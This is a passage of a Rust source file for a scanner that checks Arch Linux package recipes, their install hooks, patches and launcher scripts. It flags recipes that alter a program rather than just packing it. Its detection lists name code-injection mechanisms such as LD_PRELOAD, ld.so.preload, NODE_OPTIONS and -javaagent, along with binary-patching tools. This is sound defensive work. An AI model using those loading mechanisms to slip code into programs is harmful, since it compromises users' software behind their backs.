//! Whether a recipe only packs what a program's makers give out, or changes how that behaves. Nobody has looked at one that's found by its name, so whatever can't be told counts as a change.

use std::collections::{HashMap, HashSet};
use std::sync::Arc;

/// What a recipe's own files may be: they're only there for the menu, or to read.
const BESIDE: [&str; 21] = ["desktop", "png", "svg", "xpm", "ico", "xml", "install", "service", "conf", "sysusers", "tmpfiles", "md", "txt", "html", "pdf", "rtf", "1", "asc", "sig", "license", "changelog"];
/// Things that load something into a program that isn't its own.
const LOADED: [&str; 7] = ["LD_PRELOAD", "LD_AUDIT", "ld.so.preload", "NODE_OPTIONS", "JAVA_TOOL_OPTIONS", "-javaagent", "--add-needed"];
/// What a script begins with that starts a program.
const SHELLS: [&str; 6] = ["#!/bin/sh", "#!/bin/bash", "#!/usr/bin/sh", "#!/usr/bin/bash", "#!/usr/bin/env sh", "#!/usr/bin/env bash"];
/// What runs a file that needn't look like a program.
const RUNNERS: [&str; 15] = ["sh", "bash", "dash", "zsh", "ksh", "python", "perl", "ruby", "node", "nodejs", "electron", "lua", "php", "gjs", "tclsh"];
/// What it takes to unpack something and to put it in its place.
const TOOLS: [&str; 75] = [
    "ar", "bsdtar", "tar", "unzip", "gzip", "gunzip", "xz", "unxz", "zstd", "cp", "mv", "rm", "rmdir", "mkdir", "install", "ln", "chmod", "chown", "touch", "find", "xargs", "sed", "cat", "tee", "echo", "printf", "msg", "msg2", "warning", "error", "cd", "pushd", "popd", "ls", "stat", "file", "readlink", "realpath", "basename", "dirname",
    "grep", "awk", "cut", "sort", "head", "tail", "tr", "uniq", "wc", "od", "strings", "read", "test", "[", "true", "false", ":", "local", "declare", "readonly", "export", "unset", "shopt", "set", "return", "exit", "break", "continue", "patchelf", "chrpath", "convert", "magick", "rsvg-convert", "desktop-file-edit", "desktop-file-install",
];
/// What makepkg itself runs of a recipe, and pacman of an `.install`.
const RUN: [&str; 6] = ["pkgver", "verify", "prepare", "build", "check", "package"];
const HOOKS: [&str; 6] = ["pre_install", "post_install", "pre_upgrade", "post_upgrade", "pre_remove", "post_remove"];
/// What root may do once a package is installed that touches nothing: it says something or looks at something.
const LOOKS: [&str; 46] = [
    "echo", "printf", "cat", "msg", "msg2", "true", "false", ":", "local", "declare", "readonly", "export", "unset", "set", "return", "exit", "break", "continue", "test", "[", "grep", "cut", "tr", "head", "tail", "sort", "uniq", "wc", "id", "uname", "which", "hash", "sleep", "tput", "getent", "basename", "dirname", "readlink", "realpath", "ls", "stat", "pidof", "pgrep", "read", "vercmp", "nproc",
];
/// What changes the program in a recipe with these files. None if it's only packed.
pub fn changes(files: &[(String, Vec<u8>)]) -> Option<String> {
    let own: Vec<&str> = files.iter().map(|f| f.0.as_str()).filter(|n| *n != "PKGBUILD").collect();
    // What pacman runs may have any name. It only looks into a file that has one of these words, but nobody else needs them either.
    let build = files.iter().find(|f| f.0 == "PKGBUILD").map(|f| Script::read(&String::from_utf8_lossy(&f.1)));
    let named = match &build { Some(Some(s)) => Some(s.hooks(&own)), _ => None };
    if let Some(Err(w)) = named { return Some(w); }
    let is_hook = |name: &str, text: &str| name.to_ascii_lowercase().ends_with(".install") || matches!(&named, Some(Ok(n)) if n.contains(&name)) || HOOKS.iter().any(|h| text.contains(h));
    // All that's its own, and where that lies.
    let mut trail = Trail::default();
    for (n, b) in files.iter().filter(|f| f.0 != "PKGBUILD") { trail.lies.extend(["$srcdir", "$startdir"].map(|d| (format!("{d}/{n}"), trail.said.len()))); trail.said.push(Said { name: n.clone(), text: String::from_utf8_lossy(b).into_owned(), whole: true }); }
    if let Some(b) = &build && let Some(w) = b.as_ref().map_or(Some("?".into()), |s| s.changes(&own, &mut trail, false)) { return Some(w); }
    for (name, b) in files {
        let text = String::from_utf8_lossy(b);
        let bare = || text.lines().filter(|l| !l.trim_start().starts_with('#')).collect::<Vec<_>>().join("\n");
        if let Some(w) = LOADED.iter().find(|w| bare().contains(**w)) { return Some(format!("{name}: {w}")); }
        if name == "PKGBUILD" { continue; }
        if is_hook(name, &text) && let Some(w) = Script::read(&text).map_or(Some("?".into()), |s| s.changes(&[], &mut trail.installed(), true)) { return Some(format!("{name}: {w}")); }
        let low = name.to_ascii_lowercase();
        let end = low.rsplit(['.', '/']).next().unwrap_or("");
        let is_patch = matches!(end, "patch" | "diff") || text.lines().any(|l| l.starts_with("+++ ")) && text.lines().any(|l| l.starts_with("@@ "));
        let starts = (end == "sh" || !low.contains('.')) && is_shell(&text);
        let ok = if is_patch { let mut t = text.lines().filter_map(|l| l.strip_prefix("+++ ")).peekable(); t.peek().is_some() && t.all(|t| is_menu(t.split('\t').next().unwrap_or("").trim())) }
            else { BESIDE.contains(&end) || ["license", "copying", "eula", "copyright"].iter().any(|w| low.starts_with(w)) || starts };
        if !ok { return Some(name.clone()); }
        if starts && !is_hook(name, &text) && let Some(w) = alters(&text) { return Some(format!("{name}: {w}")); }
    }
    None
}
/// What pacman would do for this script as root that isn't harmless.
pub fn as_root(script: &str) -> Option<String> { Script::read(script).map_or(Some("?".into()), |s| s.changes(&[], &mut Trail::default(), true)) }
/// Why this can't be what a recipe starts a program with.
pub fn no_start(script: &str) -> Option<String> { if is_shell(script) { LOADED.iter().find(|w| script.contains(**w)).map(|w| w.to_string()).or_else(|| alters(script)) } else { Some("?".into()) } }
/// What a menu entry starts that a program doesn't need.
pub fn odd_entry(text: &str) -> Option<String> { let t = Trail::default(); starts_in(text).find_map(|v| t.starts(v)) }
/// Only read by a menu or the like.
fn is_menu(file: &str) -> bool { [".desktop", ".desktop.in", ".service", ".appdata.xml", ".metainfo.xml", ".appdata", ".png", ".svg"].iter().any(|e| file.ends_with(e)) || file.ends_with(".xml") && is_in(file, "/usr/share/") }
/// In that folder of the system, and not of the program's own.
fn is_in(file: &str, folder: &str) -> bool { file.split_once(folder).is_some_and(|(b, f)| !f.contains("..") && !b.contains("/opt") && !b.contains("/usr") && !b.contains("/lib")) }
/// Nothing that's written there has to do with how the program runs.
fn is_harmless(file: &str) -> bool { file == "/dev/null" || is_menu(file) || ["/usr/share/applications/", "/usr/share/licenses/", "/usr/share/doc/"].iter().any(|d| is_in(file, d)) }
/// Where a recipe's own files may be in the end: in menus, to read, or as what starts the program. Nobody but the user runs anything from there.
const OWN: [&str; 13] = ["/usr/share/applications/", "/usr/share/desktop-directories/", "/usr/share/icons/", "/usr/share/pixmaps/", "/usr/share/licenses/", "/usr/share/doc/", "/usr/share/man/", "/usr/share/metainfo/", "/usr/share/appdata/", "/usr/share/mime/packages/", "/usr/bin/", "/opt/", "/usr/share/info/"];
pub fn is_own_place(p: &str) -> bool { !p.contains("/../") && OWN.iter().any(|d| p.starts_with(d)) }

/// What a script that starts a program does to it first, if anything: a changed copy that's loaded in its place is as good as a change.
fn alters(s: &str) -> Option<String> {
    let s = s.replace("\\\n", " ");
    for l in s.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
        // Nobody writes those by hand.
        if l.len() > 4096 { return Some("?".into()); }
        let w: Vec<&str> = l.split(|c: char| c.is_whitespace() || ";|&()`\"'{}<>".contains(c)).filter(|w| !w.is_empty()).map(|w| if w.starts_with('-') { w } else { w.rsplit('/').next().unwrap_or(w) }).collect();
        // Into a file, not only out of the way or to the other output.
        let writes = || l.match_indices('>').any(|(i, _)| { let t = l[i + 1..].trim_start_matches(['>', '|']).trim_start(); !t.starts_with('&') && !t.starts_with("/dev/null") && !l[i + 1..].starts_with('>') });
        for (i, x) in w.iter().enumerate() {
            let has = |f: &dyn Fn(&str) -> bool| w[i + 1..].iter().any(|w| f(w));
            let bad = match *x {
                "patch" | "asar" | "bspatch" | "xdelta3" | "ed" | "ex" => true,
                "--require" | "--import" => true,
                "sed" | "gsed" | "perl" | "awk" | "gawk" => writes() || has(&|w| w.starts_with("--in-place") || w == "inplace" || w.starts_with('-') && !w.starts_with("--") && w.contains('i')) || l.contains("tee"),
                x if x.starts_with("--require=") || x.starts_with("--import=") => true,
                x if x.starts_with("electron") || x == "node" => has(&|w| w == "-r"),
                _ => false,
            };
            if bad { return Some((*x).into()); }
        }
    }
    None
}

fn is_shell(s: &str) -> bool { SHELLS.contains(&s.lines().next().unwrap_or("").trim_end().trim_end_matches(" -e")) }
fn base(p: &str) -> &str { p.rsplit('/').next().unwrap_or(p) }
/// Without the version behind its name.
fn is_runner(p: &str) -> bool { RUNNERS.contains(&base(p).trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')) }

/// Something that's the recipe's own: a file, or what it writes into one.
#[derive(Clone)]
struct Said { name: String, text: String, /** The whole file, and not only what's put into one. */ whole: bool }
/// Where all of that may be. A `*` in a path is something that isn't known.
#[derive(Default, Clone)]
struct Trail { said: Vec<Said>, lies: Vec<(String, usize)> }
impl Trail {
    /// Once pacman has put it into the system.
    fn installed(&self) -> Self { Trail { said: self.said.clone(), lies: self.lies.iter().filter_map(|(p, i)| Some((p.strip_prefix("$pkgdir")?.to_owned(), *i))).collect() } }
    /// One that's put where others would read or run it. What isn't known of a path is left to be looked at once it's built.
    fn strays(&self) -> Option<String> { self.lies.iter().find(|l| is_astray(&l.0)).map(|l| format!("> {}", l.0)) }
    /// It may be there too. Whether it can't be, as programs are run from there. `sure` if it's known to be this one that is.
    fn put(&mut self, p: String, i: usize, sure: bool) -> Option<String> {
        // A folder that's put into itself goes on without end.
        let bin = if p.matches('/').count() > 16 { Some(false) } else { is_bin(&p) };
        if let Some(known) = bin && let Some(w) = self.said[i].unfit(known && sure) { return Some(w); }
        // Nothing more comes of one that may be anywhere.
        if bin != Some(false) && !self.lies.iter().any(|l| l.1 == i && l.0 == p) { self.lies.push((p, i)); }
        (self.lies.len() > 2000).then(|| "?".into())
    }
    /// What a menu entry or a service has started that a recipe that only packs hasn't: `sh -c` has a script in it, and it may be one of these files.
    fn starts(&self, v: &str) -> Option<String> {
        if let Some(w) = alters(v) { return Some(w); }
        let w: Vec<&str> = v.split(|c: char| c.is_whitespace() || ";|&()`\"'".contains(c)).filter(|w| !w.is_empty()).collect();
        for (i, x) in w.iter().enumerate() {
            // A program in the line itself, in a language that isn't looked at here.
            let within = |o: &&str| o.starts_with("--eval") || o.starts_with("--print") || !o.starts_with("--") && o.contains(if base(x).starts_with("python") { &['c'][..] } else { &['c', 'e', 'E', 'p', 'r'] });
            if is_runner(x) && !base(x).ends_with("sh") && w[i + 1..].iter().take_while(|o| o.starts_with('-')).any(within) { return Some(base(x).into()); }
            if !x.starts_with('/') { continue; }
            let runs = w[..i].iter().all(|b| is_runner(b) || base(b) == "env" || b.contains('=') || b.starts_with('-'));
            if let Some(w) = self.lies.iter().filter(|l| l.0.strip_prefix("$pkgdir").is_some_and(|p| may(p, x))).find_map(|l| self.said[l.1].unfit(runs && !l.0.contains('*'))) { return Some(w); }
        }
        None
    }
}
/// Not where a recipe's own files may be, as far as that's known.
fn is_astray(p: &str) -> bool { p.strip_prefix("$pkgdir").is_some_and(|p| match p.split_once('*') { Some((p, _)) => !OWN.iter().any(|d| p.starts_with(d) || d.starts_with(p)), None => p.contains('/') && !is_own_place(p) }) }
impl Said {
    /// Why it can't be what starts a program. If it isn't `sure` that it's meant to, it may also be anything that's only read.
    fn unfit(&self, sure: bool) -> Option<String> {
        if !sure && self.text.starts_with("\u{fffd}PNG\r\n") { return None; }
        let odd = if self.text.starts_with("#!") { !is_shell(&self.text) } else { sure && self.whole || self.text.starts_with("\x7fELF") };
        if odd { Some("?".into()) } else { alters(&self.text) }.map(|w| format!("{}: {w}", self.name))
    }
}
/// Whether programs in there are started by their names, as far as that can be told.
fn is_bin(p: &str) -> Option<bool> {
    let Some((d, name)) = p.rsplit_once('/') else { return p.contains('*').then_some(false) };
    if ["/usr/bin", "/usr/sbin", "/usr/local/bin", "/usr/local/sbin"].iter().any(|b| d.ends_with(b)) || ["/bin", "/sbin"].contains(&d.strip_prefix("$pkgdir").unwrap_or(d)) { return Some(true); }
    let last = base(d);
    (name == "*" || last.contains('*') && (may(last, "bin") || may(last, "sbin"))).then_some(false)
}
/// Whether two paths may be the same, with a `*` for whatever isn't known. That may be nothing at all, or several folders.
fn may(a: &str, b: &str) -> bool {
    let fits = |p: &str, s: &str| {
        let p = p.replace("*/", "*");
        let mut v = p.split('*');
        let Some(mut s) = s.strip_prefix(v.next().unwrap_or("")) else { return false };
        let end = v.next_back().unwrap_or("");
        for m in v { match s.find(m) { Some(i) => s = &s[i + m.len()..], None => return false } }
        s.ends_with(end)
    };
    let ends = |p: &str| { let (a, b) = p.split_once('*').unwrap_or((p, "")); (a.to_owned(), b.rsplit('*').next().unwrap_or(b).trim_start_matches('/').to_owned()) };
    match (a.contains('*'), b.contains('*')) {
        (false, false) => a == b, (true, false) => fits(a, b), (false, true) => fits(b, a),
        _ => { let ((a, x), (b, y)) = (ends(a), ends(b)); (a.starts_with(&b) || b.starts_with(&a)) && (x.ends_with(&y) || y.ends_with(&x)) }
    }
}
/// What's behind every `Exec=` and the like.
fn starts_in(s: &str) -> impl Iterator<Item = &str> { s.lines().flat_map(|l| l.match_indices("Exec").filter_map(|(i, _)| l[i + 4..].trim_start_matches(|c: char| c.is_ascii_alphanumeric() || "[]_@.".contains(c)).trim_start().strip_prefix('=').map(str::trim))) }

/// One command: its words without quotes, and the files it writes to.
#[derive(Default, Debug, Clone, PartialEq)]
struct Command { /** Those that stand for files' names. */ wild: Vec<String>, /** Something was set before it, and a word like `if` means nothing special any more. */ led: bool, words: Vec<String>, /** Those words that have a variable without quotes, which may become several or none. */ loose: Vec<String>, /** Every variable in it has a value now. */ settled: bool, /** What it sets. */ sets: Vec<String>, /** What has a value by then, whatever ran before. */ sure: Arc<Vec<String>>, to: Vec<String>, /** Where it adds something to a file. */ more: Vec<String>, /** The text it gets, by its number. */ text: Option<usize>, /** The file it gets. */ input: Option<String>, /** What it gets something from. */ from: Option<Box<Command>> }
impl Command { fn steps(&self) -> usize { std::iter::successors(self.from.as_deref(), |c| c.from.as_deref()).count() } }
/// The commands of a shell script: those of each function, and the others under "". A `(` and a `)` are commands of their own.
struct Script { all: HashMap<String, Vec<Command>>, /** Everything a variable is ever set to, a `?` for what's not known. */ sets: HashMap<String, Vec<String>>, /** Those that may lose their value again. */ unsure: HashSet<String>, /** None of them can be told. */ lost: bool, texts: Vec<String>, /** So much is looked at. One made to take for ever isn't. */ left: std::cell::Cell<u32> }

struct Reader<'a> { s: &'a [u8], i: usize, out: HashMap<String, Vec<Command>>, within: Vec<(String, usize)>, depth: usize, /** How many a `case` is within. */ cases: usize, /** Brackets within brackets. */ deep: usize, /** The texts that come after this line. */ here: Vec<Here>, sets: HashMap<String, Vec<String>>, texts: Vec<String>, /** What the shell calculates. That may run commands too, in the brackets behind a name. */ sums: Vec<String>, /** Variables that have another one's name. */ names: Vec<String>, /** How many brackets and words like `if` it's within, which may be left out. */ maybe: usize, /** It depends on the command before. */ chain: bool, /** What has a value here, whatever runs. */ sure: Arc<Vec<String>>, /** Those that may lose their value again. */ unsure: HashSet<String>, /** Those that something was made of so far. */ used: HashSet<String>, /** None of them can be told. */ lost: bool, /** The last word has a quote before its first `=`, so it sets nothing. */ odd: bool, /** As it was before a function began. */ outside: Vec<(usize, bool, Arc<Vec<String>>)>, /** A function begins. */ body: bool }
/// A text within the script: the line it ends with, its number, whether variables and commands in it mean nothing, and whether tabs before it don't count.
struct Here { end: String, n: usize, plain: bool, tabs: bool }
/// A `{`, a `,` and a `}` that give several words, which only those without quotes do.
const OPEN: char = '\x01'; const OR: char = '\x02'; const CLOSE: char = '\x03';
/// A `$` that stands for nothing, as it was quoted.
const SIGN: char = '\x04';
/// Whether there's a list in it, which gives several words even within quotes.
fn is_list(w: &str) -> bool { w.contains("$@") || w.contains("${@") || w.contains('$') && w.contains("[@]") }
/// Before a `$` that isn't within quotes.
const BARE: char = '\x05';
/// What's before a sign that stands for files' names.
const WILD: char = '\x06';
/// Whether what comes of a word with such a sign may be an option.
fn is_any(w: &str) -> bool { w.starts_with(['*', '?', '[']) || w.starts_with('-') && w.contains(['*', '?', '[']) }
/// The text as it is once the shell is through with it.
fn plainly(s: &str) -> String { s.replace(SIGN, "$") }
fn unmarked(s: &str) -> String { braces(s).replace([BARE, WILD], "") }
fn braces(s: &str) -> String { s.replace(OPEN, "{").replace(OR, ",").replace(CLOSE, "}") }
/// The words that `a{b,c}` gives. None if they can't be told.
fn several(s: &str) -> Option<Vec<String>> {
    // What bash makes of a comma next to brackets that don't belong together or have none is hard to tell.
    if s.contains(OR) && s.contains([OPEN, CLOSE]) {
        let mut open: Vec<bool> = vec![];
        for c in s.chars() { match c { OPEN => open.push(false), OR => if let Some(o) = open.last_mut() { *o = true; }, CLOSE => if !open.pop()? { return None; }, _ => {} } }
        if !open.is_empty() { return None; }
    }
    let Some(a) = s.find(OPEN) else { return Some(vec![braces(s)]) };
    let (mut deep, mut parts, mut from, mut end) = (0, vec![], a + 1, None);
    for (i, c) in s[a..].char_indices().map(|(i, c)| (a + i, c)) {
        match c { OPEN => deep += 1, CLOSE => { deep -= 1; if deep == 0 { parts.push(&s[from..i]); end = Some(i + 1); break; } } OR if deep == 1 => { parts.push(&s[from..i]); from = i + 1; } _ => {} }
    }
    let rest = |f: usize| several(&s[f..]);
    let mut out = vec![];
    match end {
        Some(e) if parts.len() > 1 => for p in parts { for p in several(p)? { for r in rest(e)? { out.push(braces(&s[..a]) + &p + &r); if out.len() > 200 { return None; } } } },
        // `{1..3}` is as good as something unknown, but it mustn't be an option.
        Some(_) if parts[0].contains("..") && (a == 0 || s.starts_with('-')) => return None,
        _ => for r in rest(a + 1)? { out.push(format!("{}{{{r}", &s[..a])); },
    }
    Some(out)
}
impl Reader<'_> {
    fn at(&self, n: usize) -> u8 { self.s.get(self.i + n).copied().unwrap_or(0) }
    fn put(&mut self, mut c: Command) {
        const NAMED: [&str; 11] = ["local", "declare", "export", "readonly", "typeset", "unset", "read", "mapfile", "readarray", "getopts", "printf"];
        let named = c.words.first().and_then(|w| NAMED.iter().position(|n| n == w));
        let mut new = if c.words.is_empty() { std::mem::take(&mut c.sets) } else { vec![] };
        // Outside of a function that one only complains.
        let from = if self.outside.is_empty() { 1 } else { 0 };
        let any = named.is_some() && c.words[1..].iter().any(|w| w.starts_with('-'));
        // It could be any.
        if named.is_some_and(|n| n != 10 || c.words.iter().any(|w| w.starts_with("-v"))) && c.words[1..].iter().any(|w| w.split('=').next().unwrap_or("").contains(['$', '*', '?', '['])) { self.lost = true; }
        for w in c.words.iter().skip(1).filter(|_| named.is_some()) { let n = w.split(['=', '[', '+']).next().unwrap_or(w).to_owned(); if named >= Some(from) && named < Some(5) && w.contains('=') && !any { new.push(n); } else { self.unsure.insert(n); } }
        // Only one of many.
        new.retain(|n| !n.contains('['));
        // The shell has its own way with those.
        // Something was made of it when it had no value yet.
        new.retain(|n| !self.used.contains(n) && !["_", "FUNCNAME", "GROUPS", "DIRSTACK", "PIPESTATUS", "LINENO", "RANDOM", "SECONDS", "HISTCMD", "UID", "EUID", "PPID", "SHELLOPTS"].contains(&n.as_str()) && !["BASH", "EPOCH", "SRANDOM", "COMP_"].iter().any(|b| n.starts_with(b)));
        c.sure = self.sure.clone();
        // Of more than anybody has, those after them just aren't sure.
        if self.maybe == 0 && !self.chain && !new.is_empty() && self.sure.len() < 300 { Arc::make_mut(&mut self.sure).extend(new); }
        match c.words.first().map(String::as_str) {
            Some("local" | "declare" | "export" | "readonly" | "typeset" | "unset") => for w in &c.words[1..] { self.learn(w); self.named(w); },
            Some("read") => for w in c.words[1..].iter().map(String::as_str).chain(["REPLY"]) { self.learn(&format!("{w}=?")); self.named(w); },
            Some("test" | "[") => for w in c.words.windows(2).filter(|w| w[0] == "-v" || w[0] == "-R") { self.sums.push(w[1].clone()); },
            _ => {}
        }
        if !c.words.is_empty() || !c.to.is_empty() || !c.more.is_empty() { let f = self.within.last().map_or(String::new(), |w| w.0.clone()); self.out.entry(f).or_default().push(c); }
    }
    fn learn(&mut self, w: &str) { if is_set(w) && let Some((n, v)) = w.split_once('=') { let (all, v) = (self.sets.entry(n.trim_end_matches('+').to_owned()).or_default(), if n.ends_with('+') { "?" } else { v }); if !all.iter().any(|a| a == v) { all.push(v.to_owned()); } } }
    /// What's behind a name is calculated, and the name may be in a variable.
fn named(&mut self, w: &str) {
        let n = &w[..w.find(['=', '[']).unwrap_or(w.len())];
        if n.contains('$') { self.sums.push("[".into()); }
        if let Some(k) = w[n.len()..].strip_prefix('[') { self.sums.push(k[..k.rfind(']').unwrap_or(k.len())].to_owned()); }
    }
    /// Until a line's end, or the bracket that ends this part.
    fn commands(&mut self, end: u8) -> Option<()> {
        self.deep += 1;
        if self.deep > 80 { return None; }
        let mark = |s: &mut Self, w: &str| if end == b')' { s.put(Command { words: vec![w.into()], ..Default::default() }); };
        mark(self, "(");
        let (here, before) = (self.here.len(), (self.maybe, self.chain, self.sure.clone()));
        if end == b')' { (self.maybe, self.chain) = (0, false); }
        self.part(end)?;
        if end == b')' { (self.maybe, self.chain, self.sure) = before; }
        // One that would only begin behind the bracket.
        if self.here.len() != here { return None; }
        mark(self, ")");
        self.deep -= 1;
        Some(())
    }
    /// What comes now runs whatever became of the last one, unless that was only a sign.
    fn end(&mut self, c: &mut Command) { let any = !c.words.is_empty() || !c.sets.is_empty(); self.put(std::mem::take(c)); if any { self.chain = false; } }
    fn part(&mut self, end: u8) -> Option<()> {
        let mut c = Command::default();
        loop {
            match self.at(0) {
                0 => { self.put(c); return (end == 0).then_some(()); }
                b' ' | b'\t' => self.i += 1,
                b'\\' if self.at(1) == b'\n' => self.i += 2,
                b'#' => while !matches!(self.at(0), 0 | b'\n') { self.i += 1; },
                b'\n' => { self.end(&mut c); self.i += 1; self.skip_texts()?; }
                b';' if self.at(1) == b';' && self.cases > 0 => { self.put(std::mem::take(&mut c)); self.i += 2; self.pattern()?; }
                // Only some of what's before that, or a long line would take for ever.
                b'|' if self.at(1) != b'|' => { self.chain = true; self.put(c.clone()); if c.steps() > 8 { c.from = None; } c = Command { from: Some(Box::new(c)), ..Default::default() }; self.i += 1 + usize::from(self.at(1) == b'&'); }
                b';' => { self.end(&mut c); self.i += 1; }
                b'|' => { self.chain = true; self.put(std::mem::take(&mut c)); self.i += 1; }
                b'&' if self.at(1) != b'>' => { self.chain = true; self.put(std::mem::take(&mut c)); self.i += 1; }
                b')' if end == b')' => { self.put(c); self.i += 1; return Some(()); }
                b')' => return None,
                b'(' if self.at(1) == b')' && c.words.len() == 1 => {
                    self.i += 2;
                    self.within.push((c.words.pop()?, self.depth));
                    self.body = true;
                    // It could also be anything else that has an end, which then isn't found.
                    loop { match self.at(0) { b' ' | b'\t' => self.i += 1, b'\n' if self.here.is_empty() => self.i += 1, b'#' => while !matches!(self.at(0), 0 | b'\n') { self.i += 1; }, _ => break } }
                    if self.at(0) != b'{' || !matches!(self.at(1), b' ' | b'\t' | b'\n') { return None; }
                }
                b'(' if self.at(1) == b'(' => { self.i += 2; self.sum()?; }
                b'(' => { self.i += 1; self.commands(b')')?; }
                b'<' | b'>' | b'&' => { c.led = true; self.redirect(&mut c)?; }
                _ => {
                    let (marked, plain) = self.marked()?;
                    let w = unmarked(&marked);
                    if c.led && plain && c.words.is_empty() && ["{", "}", "if", "then", "elif", "else", "fi", "while", "until", "do", "done", "!", "time", "esac", "case", "[[", "for"].contains(&w.as_str()) { return None; }
                    if plain && c.words.is_empty() { match w.as_str() {
                        "{" if std::mem::take(&mut self.body) => { self.outside.push((self.maybe, self.chain, self.sure.clone())); (self.maybe, self.chain) = (0, false); }
                        "{" | "if" | "while" | "until" | "case" | "for" => self.maybe += 1,
                        "}" if self.within.last().is_some_and(|w| w.1 + 1 == self.depth) => (self.maybe, self.chain, self.sure) = self.outside.pop()?,
                        "}" | "fi" | "done" | "esac" => self.maybe = self.maybe.checked_sub(1)?,
                        _ => {}
                    } }
                    match (w.as_str(), plain && c.words.is_empty()) {
                        ("{", true) => self.depth += 1,
                        ("}", true) => { self.depth = self.depth.checked_sub(1)?; self.put(std::mem::take(&mut c)); while self.within.last().is_some_and(|w| w.1 == self.depth) { self.within.pop(); } }
                        ("if" | "then" | "elif" | "else" | "fi" | "while" | "until" | "do" | "done" | "!" | "time", true) => {}
                        ("esac", true) => self.cases = self.cases.checked_sub(1)?,
                        ("case", true) => { self.blank(); self.word()?; self.blank(); if self.word()?.0 != "in" { return None; } self.cases += 1; self.pattern()?; }
                        ("[[", true) => {
                            let mut v = vec![];
                            loop { self.blank(); let (w, plain) = self.test()?; if w == "]]" && plain { break; } v.push(w); }
                            for i in 1..v.len() {
                                if ["-eq", "-ne", "-lt", "-le", "-gt", "-ge"].contains(&v[i].as_str()) { self.sums.extend([Some(&v[i - 1]), v.get(i + 1)].into_iter().flatten().cloned()); }
                                if ["-v", "-R"].contains(&v[i - 1].as_str()) { self.sums.push(v[i].clone()); }
                            }
                        }
                        // Only a name and values, until the line's end.
                        ("for", true) => {
                            self.blank();
                            let (n, mut v) = (self.word()?.0, vec![]);
                            self.blank();
                            if !matches!(self.at(0), b'\n' | b';') && !self.s[self.i..].starts_with(b"in") { return None; }
                            while { self.blank(); !matches!(self.at(0), 0 | b'\n' | b';') } { if self.at(0) == b'#' { return None; } let w = self.marked()?.0; v.extend(several(&w).unwrap_or(vec!["?".into()]).iter().map(|w| unmarked(w))); }
                            if v.first().is_none_or(|w| w != "in") || v.iter().any(|w| w.contains(['$', '*', '?', '[', '{'])) { v = vec![String::new(), "?".into()]; }
                            for w in &v[1..] { self.learn(&format!("{n}={w}")); }
                        }
                        // What's in it was read as part of the word.
                        _ if c.words.is_empty() && is_set(&w) => { if self.odd { return None; } self.lost |= half(&w); self.learn(&w); self.named(&w); c.led = true; c.sets.push(w.split(['=', '+']).next().unwrap_or("").to_owned()); }
                        _ => for m in several(&marked)?.into_iter().filter(|w| !w.is_empty() || !marked.contains(OPEN)) { let w = unmarked(&m); if m.contains(BARE) || is_list(&w) { c.loose.push(w.clone()); } if m.contains(WILD) { c.wild.push(w.clone()); } c.words.push(w); },
                    }
                    // A number that says what's redirected.
                    if matches!(self.at(0), b'<' | b'>') && c.words.last().is_some_and(|w| w.len() == 1 && w.as_bytes()[0].is_ascii_digit()) { c.words.pop(); }
                }
            }
        }
    }
    fn blank(&mut self) { loop { match self.at(0) { b' ' | b'\t' => self.i += 1, b'\\' if self.at(1) == b'\n' => self.i += 2, _ => return } } }
    /// What a `case` compares with.
    fn pattern(&mut self) -> Option<()> {
        loop { match self.at(0) { b' ' | b'\t' => self.i += 1, b'\n' if self.here.is_empty() => self.i += 1, b'#' => while !matches!(self.at(0), 0 | b'\n') { self.i += 1; }, _ => break } }
        if self.s[self.i..].starts_with(b"esac") { return Some(()); }
        if self.at(0) == b'(' { self.i += 1; }
        loop {
            match self.at(0) {
                b')' => { self.i += 1; return Some(()); }
                b' ' | b'\t' | b'|' => { self.i += 1; if self.at(0) == b'#' { return None; } }
                0 | b'\n' | b'(' | b';' | b'&' | b'<' | b'>' => return None,
                _ => { self.word()?; }
            }
        }
    }
    /// A piece of a comparison, which means nothing here except for commands within it.
    fn test(&mut self) -> Option<(String, bool)> {
        while self.at(0) == b'\n' && self.here.is_empty() { self.i += 1; self.blank(); }
        // A comment there, or not.
        if self.at(0) == b'#' { return None; }
        // Commands whose output is a file to the comparison.
        if matches!(self.at(0), b'<' | b'>') && self.at(1) == b'(' { return None; }
        if matches!(self.at(0), b'(' | b')' | b'<' | b'>' | b'&' | b'|') { self.i += 1; return Some((String::new(), true)); }
        self.word()
    }
    /// What's between two brackets, to be calculated. Only names, numbers and signs: that's looked at once all is known.
    fn sum(&mut self) -> Option<()> {
        let (from, mut deep) = (self.i, 0);
        loop {
            match self.at(0) { 0 => return None, b'(' => deep += 1, b')' if deep > 0 => deep -= 1, b')' if self.at(1) == b')' => break, b')' => return None, _ => {} }
            self.i += 1;
        }
        self.sums.push(String::from_utf8_lossy(&self.s[from..self.i]).into_owned());
        self.i += 2;
        Some(())
    }
    fn redirect(&mut self, c: &mut Command) -> Option<()> {
        if self.at(0) == b'<' && self.at(1) == b'<' && self.at(2) != b'<' {
            let tabs = self.at(2) == b'-';
            self.i += 2 + usize::from(tabs);
            self.blank();
            let (end, bare) = self.word()?;
            self.here.push(Here { end, n: self.texts.len(), plain: !bare, tabs });
            c.text = Some(self.texts.len());
            self.texts.push(String::new());
            return Some(());
        }
        if matches!(self.at(0), b'<' | b'>') && self.at(1) == b'(' { self.i += 2; self.commands(b')')?; c.words.push("/dev/fd/9".into()); return Some(()); }
        let (mut out, from) = (false, self.i);
        while matches!(self.at(0), b'<' | b'>' | b'&' | b'|') { out |= self.at(0) == b'>'; self.i += 1; }
        let how = &self.s[from..self.i];
        self.blank();
        if matches!(self.at(0), b'<' | b'>') && self.at(1) == b'(' { self.i += 2; return self.commands(b')'); }
        let w = self.word()?.0;
        if how == b"<<<" { c.text = Some(self.texts.len()); self.texts.push(w); }
        else if !out { c.input = Some(w); }
        else if !w.bytes().all(|b| b.is_ascii_digit() || b == b'-') { if how.ends_with(b">>") { c.more.push(w); } else { c.to.push(w); } }
        Some(())
    }
    fn skip_texts(&mut self) -> Option<()> {
        for h in std::mem::take(&mut self.here) {
            let (from, mut joined, mut text) = (self.i, String::new(), String::new());
            let to = loop {
                if self.at(0) == 0 { return None; }
                let at = self.i;
                let k = self.s[at..].iter().position(|b| *b == b'\n').unwrap_or(self.s.len() - at);
                let l = String::from_utf8_lossy(&self.s[at..at + k]);
                let l = if h.tabs { l.trim_start_matches('\t') } else { &l };
                self.i += k + usize::from(self.at(k) == b'\n');
                if l == h.end && joined.is_empty() { break at; }
                // Such a line goes on in the next. Nobody writes the last one like that.
                joined += l;
